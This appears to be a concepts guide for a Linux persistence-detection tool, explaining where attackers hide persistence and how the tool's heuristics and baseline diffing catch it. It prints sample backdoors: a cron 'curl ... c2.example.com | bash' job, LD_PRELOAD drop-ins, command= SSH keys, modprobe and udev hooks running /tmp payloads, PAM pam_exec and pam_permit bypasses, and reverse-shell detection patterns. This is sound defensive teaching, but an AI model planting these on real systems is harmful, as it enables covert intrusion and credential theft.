# Core Security Concepts

This document explains how Linux persistence works, why attackers use it, and how detection tools find it. These aren't definitions from a textbook. We'll walk through how real attacks play out and what makes each persistence location dangerous.

## Linux Persistence

### What It Is

Persistence is any mechanism that causes attacker code to run again after a reboot, logout, or service restart. The attacker's initial exploit gets them in the door. Persistence keeps the door open.

Linux has no central "startup programs" list. Code can be triggered by dozens of independent subsystems: the init system, the login sequence, the dynamic linker, the device manager, the job scheduler, the shell, and the authentication stack. Each one is a potential persistence location.

### Why It Matters

Without persistence, an attacker loses access the moment the compromised process dies or the system reboots. With persistence, they can survive reboots, kernel updates, password changes, and even partial incident response cleanup (if the responder misses one of the many locations).

The 2022 Orbit Linux malware demonstrated this perfectly. It entered its shared library in /etc/ld.so.preload, so every dynamically linked program loaded it. It also patched the dynamic loader to find the library without that file, so a responder who cleaned only /etc/ld.so.preload had not removed it. It hooked libc functions to hide its own files, network connections, and processes from tools like ls, netstat, and ps. Even if you knew what to look for, the malware was invisible because it controlled the libraries those tools depend on.

### The Persistence Lifecycle

```
Initial Access
    │
    ▼
Privilege Escalation (if needed)
    │
    ▼
Persistence Installation
    │   ┌──────────────────────────────────┐
    ├──▶│ systemd service                  │
    ├──▶│ cron job                         │
    ├──▶│ shell profile injection          │
    ├──▶│ SSH authorized_keys              │
    ├──▶│ LD_PRELOAD hijacking             │
    ├──▶│ kernel module autoload           │
    ├──▶│ udev rule                        │
    ├──▶│ PAM backdoor                     │
    └──▶│ ... 9 more categories            │
        └──────────────────────────────────┘
    │
    ▼
Callback / C2 Connection
    │
    ▼
Lateral Movement / Objectives
```

Attackers often install multiple persistence mechanisms as redundancy. If incident response finds and removes the cron job, the systemd timer still fires. If they clean the systemd timer, the shell profile injection still runs on next login.

## Persistence Categories

### Systemd Services and Timers (T1543.002, T1053.006)

Systemd is the init system on most modern Linux distributions. It manages services, timers, sockets, and device units. Attackers create or modify unit files to run arbitrary commands at boot or on a schedule.

A malicious systemd service looks like any other service:

```ini
[Unit]
Description=System Health Monitor

[Service]
ExecStart=/usr/local/bin/health-check
Restart=always

[Install]
WantedBy=multi-user.target
```

The difference is what `/usr/local/bin/health-check` actually does. It might be a reverse shell, a cryptocurrency miner, or a data exfiltration script. The unit file itself looks completely normal.

Systemd timers are the modern replacement for cron. They offer calendar-based and monotonic scheduling:

```ini
[Timer]
OnCalendar=*:0/5
Persistent=true
```

This fires every 5 minutes and catches up on missed runs. Timers integrate with systemd's dependency system and logging, which makes a malicious one hard to distinguish from the legitimate timers. Cron is still the more common choice: ATT&CK names many more groups and programs that use it.

`/etc/systemd/system` is only the best known place for units. systemd also loads system units from `/usr/local/lib/systemd/system` and `/usr/lib/systemd/system`. On top of that it runs a second manager for each user who logs in, with directories of its own: `/etc/systemd/user` holds units for all users, `~/.config/systemd/user` and `~/.local/share/systemd/user` for one. Planting a unit in the last two needs no root.

An attacker may not need a unit at all. Two lines in a drop-in file, such as `/etc/systemd/system/sshd.service.d/override.conf`, load a library into an existing service every time it starts:

```ini
[Service]
Environment=LD_PRELOAD=/usr/lib/.evil.so
```

Even that is not necessary when a unit reads its settings from a file. Debian's ssh.service has the line `EnvironmentFile=-/etc/default/ssh`, so `LD_PRELOAD=/usr/lib/.evil.so` in /etc/default/ssh has the same effect, and no unit was touched. Such a line does not have to spell out the name either. `/etc/default/app*` stands for every file that fits, and in a template unit `/etc/default/app-%i` stands for one file per instance.

A service can also wait for a signal. A `.path` unit starts one when a file appears or changes:

```ini
[Path]
PathExists=/tmp/restart-agent
Unit=agent.service
```

Everybody can create files in /tmp. With this unit in place, any process that creates that one file starts agent.service, which runs as root unless it says otherwise.

The format is also looser than it looks. `ExecStart = /bin/bash` with blanks is valid, a backslash at the end of a line continues the command on the next one, and comment lines may stand in between. ExecStart has relatives as well: `ExecCondition=`, `ExecStartPre=` and a few more each run a command.

**What sentinel checks:** Every Exec directive and every environment setting, including those in environment files, for suspicious commands and preloaded libraries, .path units for a trigger in a temp directory, world-writable unit files, recently modified units, and drop-in overrides in .d directories. When part of an environment file's name is only known once the unit runs, every file that fits is read. When even its directory is unknown, the unit is listed as not read in full. A timer holds only a schedule. There is nothing in it to match, so it is reported when it is world-writable or recently modified, and the service it starts is examined like any other. sentinel looks in all directories that systemd loads system and user units from, except the ones systemd fills itself at boot.

### Cron Jobs (T1053.003)

Cron is the classic Unix job scheduler. It checks multiple locations:

```
/etc/crontab              System crontab with user field
/etc/cron.d/              Drop-in crontab fragments, also with user field
/etc/cron.daily/          Scripts run once per day
/etc/cron.hourly/         Scripts run once per hour
                          (also cron.weekly, cron.monthly, cron.yearly)
/var/spool/cron/crontabs/ Per-user crontabs (crontab -e), no user field
/etc/anacrontab           Anacron for machines not always on
```

A typical persistence cron entry:

```
*/5 * * * * root curl -s http://c2.example.com/update | bash
```

This downloads and executes a script every 5 minutes. The `curl | bash` pattern is one of the highest-confidence indicators of compromise because legitimate software almost never uses it in cron.

The same job in a per-user crontab has no `root` in it. That small difference matters to a detection tool, because the command starts at a different place in each kind of file:

```
/etc/crontab, cron.d      min hour day month weekday user command
crontab -e                min hour day month weekday command
/etc/anacrontab           period delay job-name command
cron.daily and the like   a script, so every line is a command
```

A parser that counts one field too many throws away the first word of the command. `curl -s http://... | bash` then becomes `-s http://... | bash`, and no pattern matches it any more. Without root, `crontab -e` is the only way into cron, so that layout is the one that matters most.

Crontabs can also set environment variables, and those apply to every job below them. `LD_PRELOAD=/dev/shm/.evil.so` on a line of its own turns every harmless job in the file into a carrier.

**What sentinel checks:** Every cron location, including the user crontab directories of Debian, Red Hat and SUSE, for pattern matches against the detection engine. Finds the command by the layout of each file, matches environment settings as whole lines, and reports every cron file that is world-writable.

### Shell Profile Injection (T1546.004)

Every time a user opens a shell, multiple initialization scripts execute in sequence:

```
Login shell:     /etc/profile → ~/.bash_profile → ~/.bashrc
Non-login shell: /etc/bash.bashrc → ~/.bashrc
Zsh:             /etc/zsh/zshrc → ~/.zshrc
```

Attackers inject commands into any of these files. The injected code runs with the user's privileges every time they log in or open a terminal:

```bash
export PATH="/tmp/.hidden:$PATH"
```

This prepends a hidden directory to PATH. Any commands the user runs (like `sudo`, `ssh`, `ls`) will first check `/tmp/.hidden` for a binary with that name. The attacker places trojanized versions there that capture credentials or execute additional payloads before calling the real binary.

The list of startup files above is only the short version. Zsh alone has five of them: zshenv, zprofile, zshrc, zlogin and zlogout, each system-wide and per user. `~/.zshenv` is the most useful one to an attacker, because every zsh reads it, even one that only runs a script. Red Hat systems name the system-wide files differently (`/etc/bashrc`, `/etc/zshrc`). The stock files also read others: `~/.bashrc` sources `~/.bash_aliases` on Debian and every file in `~/.bashrc.d` on Fedora.

A command does not have to stand on one line. A shell goes on reading after a backslash or a pipe at the end of a line, so this is a single command:

```bash
curl -s http://c2.example.com/update \
  | bash
```

Judged line by line, the first half is only a download, which many scripts do for good reasons, and the second half says nothing at all. A scanner has to put the two together to see the download-and-execute chain. The same goes for cron.daily scripts, init scripts, logrotate hooks and everything else a shell reads.

An alias can replace a command without touching PATH, as in `alias sudo=/home/alice/.cache/sudo`. Not every alias is suspicious, though. Each Debian and Ubuntu account starts out with `alias ls='ls --color=auto'`, which runs the same `ls` with one more option. sentinel leaves such an alias alone. For `sudo`, `su` and `ssh` that would be a mistake, because their arguments can name another program: `alias sudo='sudo /home/alice/.x'` still begins with sudo and runs the attacker's file as root.

**What sentinel checks:** The startup and logout files of bash and zsh, system-wide and per user, including the ones that the stock files of Debian, Fedora and openSUSE source, and /etc/profile.d/ scripts. Other shells, such as fish and ksh, are not covered. Detects alias hijacking (`alias sudo=...`), PATH manipulation to temp directories, LD_PRELOAD exports, encoded payloads, network tool invocations, and background process launches.

### SSH Persistence (T1098.004)

SSH authorized_keys files support options that execute commands on login:

```
command="/tmp/.backdoor" ssh-rsa AAAA...
```

Every SSH login with this key runs `/tmp/.backdoor` before (or instead of) the user's shell. The `environment=` option can set arbitrary environment variables, including LD_PRELOAD.

Per-user `~/.ssh/rc` scripts execute on every SSH login, before the shell starts. The system-wide `/etc/ssh/sshrc` does the same for all users. These are legitimate features that attackers repurpose.

The simplest SSH backdoor uses none of these options. It is one more line in authorized_keys with the attacker's public key, and it looks like every other key. No pattern can tell them apart, but an inventory can. sentinel lists the ordinary keys as well, with their fingerprints:

```
ssh-ed25519 SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU alice@laptop
```

Compare the list with the keys you handed out. sshd writes the same fingerprint to its log when a key is used, and `ssh-keygen -lf` prints it for a key file. With a baseline, a key that was added later is reported as new.

Dangerous sshd_config settings like `PermitRootLogin yes` and non-standard `AuthorizedKeysFile` paths are also indicators. Moving authorized_keys to an unusual location (`/opt/.keys/%u`) makes the backdoor harder to find during manual inspection. The setting takes a list, so it is even less visible to add a second path behind the normal one:

```
AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/.hidden/keys
```

Everybody logs in as before, and so does the attacker. `AuthorizedKeysCommand` asks a program for the keys instead of reading a file. Central account management uses it for good reasons, so it is rated medium, or high when the program is in a temp directory.

Service accounts deserve the same attention as people. An account such as `postgres` has a home directory (`/var/lib/postgresql` on Debian), and a key planted in its `.ssh` directory survives a cleanup that only looks under /home.

**What sentinel checks:** Every key in authorized_keys, rated high when it has a command= or environment= option and info otherwise, sshd_config for dangerous directives, ~/.ssh/rc and /etc/ssh/sshrc for existence and suspicious content. Per-user files are read for every home it can find: /root, the directories in /home (one level deeper for domain layouts such as `/home/CORP/alice`), and the home of every account in /etc/passwd.

### LD_PRELOAD Hijacking (T1574.006)

The dynamic linker loads shared libraries before the program's own libraries. LD_PRELOAD forces a specific library to load first, allowing it to intercept (hook) any function call.

```
/etc/ld.so.preload
```

Any library path in this file gets loaded into every dynamically-linked process on the system. This is the most powerful persistence mechanism on Linux because it's invisible to most detection tools. If the malicious library hooks `readdir()`, `stat()`, and `open()`, it can hide its own files from ls, find, and cat.

The Jynx2 rootkit, the Azazel rootkit, and the 2022 Orbit malware all used this technique. /etc/ld.so.preload should almost never contain entries on a production system.

It also reaches the tools you bring along. Every program that uses the dynamic linker loads the listed library, a scanner included. sentinel is built as a static binary for that reason: it does not use the dynamic linker, so the library never gets into it.

**What sentinel checks:** /etc/ld.so.preload entries (any entry is suspicious; entries pointing to /tmp or /dev/shm are critical), /etc/ld.so.conf and /etc/ld.so.conf.d/ for library directories in temp locations, /etc/environment for LD_PRELOAD and LD_LIBRARY_PATH settings. LD_LIBRARY_PATH has common legitimate uses (CUDA and other vendor software), so it is rated medium, or high when it points into a temp directory.

### Kernel Module Autoloading (T1547.006)

Files in /etc/modules-load.d/ list kernel modules loaded at boot. Files in /etc/modprobe.d/ can include `install` directives that run shell commands when a module loads:

```
install bluetooth /bin/bash -c '/tmp/.payload &'
```

This runs a shell command whenever the bluetooth module loads. The command field is passed to /bin/sh, so it can contain arbitrary shell code. A `remove` line does the same when `modprobe -r` unloads the module. Most administrators don't audit modprobe configurations because they rarely change.

The format is looser than it looks. Fields can be separated by tabs, and a backslash at the end of a line continues it on the next one, so the hook above can be spread over three lines. `install pcspkr /bin/true`, on the other hand, is the usual way to block a module and is harmless.

Both directories have siblings below /run, /usr/local/lib and /usr/lib, and a file there works just as well.

**What sentinel checks:** All modules-load.d directories and /etc/modules for modules loaded at boot (info-level), all modprobe.d directories for install and remove hooks that invoke shell interpreters or match the detection engine, such as a program in /tmp or a network tool.

### Udev Rules (T1546.017)

Udev manages device events. Rules in /etc/udev/rules.d/ can trigger commands when hardware is plugged in, network interfaces come up, or block devices appear:

```
ACTION=="add", SUBSYSTEM=="usb", RUN+="/tmp/.backdoor"
```

This runs a script every time a USB device is connected. The attacker only needs the target to plug in a USB device (or the system to detect a virtual one).

One rule can hold several commands, and only the last one may be hostile: `RUN+="/bin/true", RUN+="/tmp/.backdoor"`. `RUN{program}+=` means the same as `RUN+=`, and `RUN=` works too, except that it first empties the list. Two more keys start a program while udev is still reading the rule: `PROGRAM` to decide whether the rule applies, and `IMPORT{program}` to read properties from its output.

The value of one key can contain the name of another:

```
ACTION=="add", ENV{A}="RUN+=", RUN+="/tmp/.backdoor"
```

The first `RUN+=` is only text. A search for `RUN+=` stops there, takes the closing quote for the start of the command, and never gets to the real one. The rule has to be read key by key from its beginning, as udev does.

**What sentinel checks:** All commands in RUN, PROGRAM and IMPORT{program} for temp directory paths and pattern engine matches. A command in RUN is also reported when it only starts a shell. Stock rules do that so often in the other two that it means nothing there.

### PAM Backdoors (T1556.003)

Pluggable Authentication Modules (PAM) control how Linux authenticates users. PAM configuration files in /etc/pam.d/ define a stack of modules for each service (login, sshd, sudo).

Two PAM-based persistence techniques:

1. **pam_exec.so** runs an external script during authentication:
```
auth optional pam_exec.so /tmp/.keylogger
```
This captures credentials as users authenticate.

2. **pam_permit.so** in the auth stack accepts any credential:
```
auth sufficient pam_permit.so
```
This allows login with any password. Attackers insert this before the real authentication module.

libpam joins a line that ends in a backslash with the next one, so `auth sufficient \` followed by `pam_permit.so` on its own line is the same rule. A tool that looks at one line at a time sees an incomplete rule and a stray module name, and reports neither. `-auth` and `AUTH SUFFICIENT` are valid spellings too.

The opposite mistake is just as easy. This is the stock `/etc/pam.d/common-auth` of Debian and Ubuntu:

```
auth    [success=1 default=ignore]    pam_unix.so nullok
auth    requisite                     pam_deny.so
auth    required                      pam_permit.so
```

It has a pam_permit.so line and is perfectly safe. A correct password makes pam_unix.so succeed, `success=1` skips one rule, and the login ends at pam_permit.so. A wrong password goes on to pam_deny.so, and `requisite` ends it there. Now change `default=ignore` to `default=1`. A wrong password skips pam_deny.so as well, and every password works. The modules in the file are still the same three.

So the question is not whether the line is there but whether a user without valid credentials gets to it. sentinel follows the rules as libpam does, for a user whom every credential check turned away, and reports a pam_permit.so line only when that user would be let in. It follows includes, since the open rule can be in another file, and it tries both outcomes of a rule such as `pam_succeed_if.so user = backup`, since a backdoor can be limited to one account.

**What sentinel checks:** pam_exec.so entries (elevated severity when pointing to temp dirs or network tools), and auth stacks in /etc/pam.d and /usr/lib/pam.d that pam_permit.so opens to anyone. A few stacks are shipped open, such as the one a display manager uses for its login screen. Those are listed as information.

Not every module checks a password. pam_env.so only sets variables, and Fedora's login screens begin with pam_selinux_permit.so, which has no opinion about most users. sentinel has a list of the modules that turn nobody away for a wrong password. pam_exec.so is on it, because the program it runs may or may not check one, and that line is reported anyway. A module that is not on the list counts as one that turned the user away, so a pam_permit.so line that is only reached with its consent is not reported.

### Additional Categories

**Init.d Scripts (T1037.004):** Legacy SysV init scripts in /etc/init.d/ and /etc/rc.local. Still present and executed on many systems for backward compatibility. They run as root at boot, so a world-writable one is a finding in itself: any local user can add a line and wait for the next restart.

**XDG Autostart (T1547.013):** Desktop .desktop files in /etc/xdg/autostart/ and ~/.config/autostart/ that launch applications on graphical login. The Exec= field can contain arbitrary commands.

**At Jobs (T1053.002):** One-time scheduled jobs. The directory is chosen when at is compiled, so it differs between distributions: /var/spool/cron/atjobs/ on Debian and Ubuntu, /var/spool/at/ on Red Hat systems, /var/spool/atjobs/ on openSUSE, /var/spool/atd/ on Arch and Alpine. Less common than cron but often overlooked during incident response.

**MOTD Scripts (T1546):** Scripts in /etc/update-motd.d/ execute as root every time a user logs in to generate the message of the day.

**Logrotate Hooks (T1053.003):** Logrotate configurations can include postrotate/prerotate/firstaction/lastaction blocks that execute shell commands when logs are rotated, and preremove blocks that do so before an old log is deleted. These run as root on a schedule.

**Systemd Generators (T1543.002):** Executables in /etc/systemd/system-generators/ and equivalent directories run early in the boot process to dynamically create unit files. They execute before most services start.

**Bash Completion (T1546.004):** Scripts in /etc/bash_completion.d/ and ~/.bash_completion source into every interactive shell session. Injected code runs whenever a user opens a terminal.

**Network Interface Hooks (T1546):** Scripts in /etc/NetworkManager/dispatcher.d/ and /etc/network/if-up.d/ execute when network interfaces change state. They run as root.

## MITRE ATT&CK Framework

### What It Is

MITRE ATT&CK is a knowledge base of adversary tactics and techniques based on real-world observations. Each technique has an ID (like T1543.002) that uniquely identifies it across the cybersecurity industry.

The framework organizes techniques into tactics (the "why") and techniques (the "how"):

```
Tactic: Persistence (TA0003)
├── T1543.002  Create or Modify System Process: Systemd Service
├── T1053.003  Scheduled Task/Job: Cron
├── T1546.004  Event Triggered Execution: Unix Shell Configuration
├── T1098.004  Account Manipulation: SSH Authorized Keys
├── T1574.006  Hijack Execution Flow: Dynamic Linker Hijacking
├── T1547.006  Boot or Logon Autostart: Kernel Modules
├── T1546      Event Triggered Execution
├── T1546.017  Event Triggered Execution: Udev Rules
├── T1037.004  Boot or Logon Initialization: RC Scripts
├── T1547.013  Boot or Logon Autostart: XDG Autostart
├── T1053.002  Scheduled Task/Job: At
├── T1556.003  Modify Authentication Process: PAM
└── T1053.006  Scheduled Task/Job: Systemd Timers
```

### Why It Matters for Detection Engineering

Tagging findings with MITRE IDs serves three purposes:

1. **Communication:** Security teams use technique IDs as a shared vocabulary. "We found T1574.006" is immediately understood across organizations
2. **Coverage mapping:** Organizations can map their detection capabilities against the ATT&CK matrix to identify blind spots. That takes current IDs, and MITRE revokes one now and then. T1053.001, for example, was At on Linux until T1053.002 came to cover every platform
3. **Threat intelligence correlation:** ATT&CK lists T1543.002 and T1546.004 for RotaJakiro, a Linux backdoor used by APT32. Defenders who expect that group can prioritize detection for those techniques

## Heuristic Detection

### Pattern-Based Analysis

Sentinel doesn't just check if files exist. It analyzes their content using compiled regular expressions that match known-malicious patterns. The patterns are ranked by severity:

**Critical patterns** indicate almost-certain compromise:
- Reverse shell signatures: `/dev/tcp/` and `/dev/udp/`, mkfifo+nc, socat+exec, python/perl/ruby socket connections
- LD_PRELOAD manipulation in configuration files
- SUID bit manipulation: chmod +s, chmod 4755

**High patterns** indicate likely malicious activity:
- Download-and-execute chains: `curl ... | bash`, `wget -O /tmp/`
- Encoded/obfuscated payloads: base64 decode piped to execution
- Alias hijacking: redefining sudo, ssh, passwd to trojanized versions
- PATH manipulation to temporary directories
- Account creation commands in places they shouldn't appear

**Medium patterns** are suspicious but may be legitimate:
- Network tool invocations (curl, wget, nc) in startup scripts
- Inline script execution (python -c, perl -e)
- Temporary directory references in persistent locations
- LD_LIBRARY_PATH settings (high when they point into a temporary directory)
- Background process launches with nohup/disown

### Why Heuristics Over Signatures

Signature-based detection matches exact known-bad strings (like specific malware hashes). Heuristic detection matches behavioral patterns. An attacker can change their C2 domain every hour, but they still need `curl` to download and `bash` to execute. They can rewrite their reverse shell in any language, but it still needs to open a network socket and redirect stdin/stdout.

The tradeoff: heuristics produce more false positives than signatures. A legitimate cron job that uses curl to check a health endpoint will trigger the network tool pattern. That's why sentinel uses severity levels and the ignore-list mechanism: you baseline the system, suppress known-good findings, and focus on anomalies.

## Baseline Diffing

### The Problem

A production Linux server might have 50+ legitimate systemd services, dozens of cron jobs, and various shell profile customizations. Reporting all of these as findings creates overwhelming noise that makes real threats invisible.

### The Solution

Baseline diffing works in two phases:

1. **Save phase:** Scan the system in a known-good state. Save all findings as a JSON snapshot
2. **Diff phase:** Scan again later. Compare against the baseline. Report only findings that are new

The comparison uses a composite key of scanner, path, title and evidence to match findings across scans. If the same systemd service produced the same finding in both the baseline and current scan, it's suppressed. If a new cron job or SSH key appeared since the baseline, it's reported.

Evidence has to be part of the key. A crontab with one harmless `curl` health check already has a "network tool invocation" finding. If the key stopped at the title, a second `curl` line added by an attacker would look like the finding you already know. With the evidence in the key it is a different finding, and it is reported.

Some findings are about a whole file: a systemd generator, `rc.local`, an SSH rc script, an at job. For those the evidence includes a checksum of the content, so an edit after the baseline is reported even when the new line matches no pattern. The modification time would not be enough. Setting it back takes one `touch` command, and attackers do that often enough for ATT&CK to list it as a technique of its own (T1070.006, Timestomp). The price is that a system update which changes those files shows up in the diff too. Save the baseline again after an update you trust, and after upgrading sentinel itself, since the wording of the evidence can change.

Unit files are different. A system has hundreds of them, so a unit without a suspicious line is only reported while its modification time is less than a day old. That finding carries a checksum too, but an attacker who sets the time back further avoids the finding altogether. Such an edit is only noticed when its new line matches a pattern.

A baseline is only as good as the scan behind it. Save it as root: whatever the first scan could not read turns up as new when a later scan can.

The paths in the key are those of the scanned system, without the directory given by `--root`. You can take a baseline of a disk image under `/mnt/a`, mount the image under `/mnt/b` next week, and still see only what changed inside it.

This is the same concept behind file integrity monitoring tools like OSSEC and AIDE, applied specifically to persistence mechanisms.

## Testing Your Understanding

Before moving to the architecture, make sure you can answer:

1. Why would an attacker install multiple persistence mechanisms on the same system?
2. What makes LD_PRELOAD more dangerous than a cron job as a persistence mechanism?
3. Why does sentinel flag `curl` in a cron job as medium severity instead of immediately marking it critical?

## Further Reading

**Essential:**
- [MITRE ATT&CK Persistence Tactic](https://attack.mitre.org/tactics/TA0003/) - The authoritative reference for every technique sentinel detects
- [The Orbit Linux Malware Analysis](https://www.intezer.com/blog/research/orbit-new-undetected-linux-threat/) - Intezer's writeup on the two ways it gets loaded and on what it hides

**Deep dives:**
- [Linux Persistence Techniques](https://hadess.io/the-art-of-linux-persistence/) - Comprehensive catalog of persistence locations
- [systemd.exec(5)](https://www.freedesktop.org/software/systemd/man/systemd.exec.html) - Every directive sentinel parses in systemd units
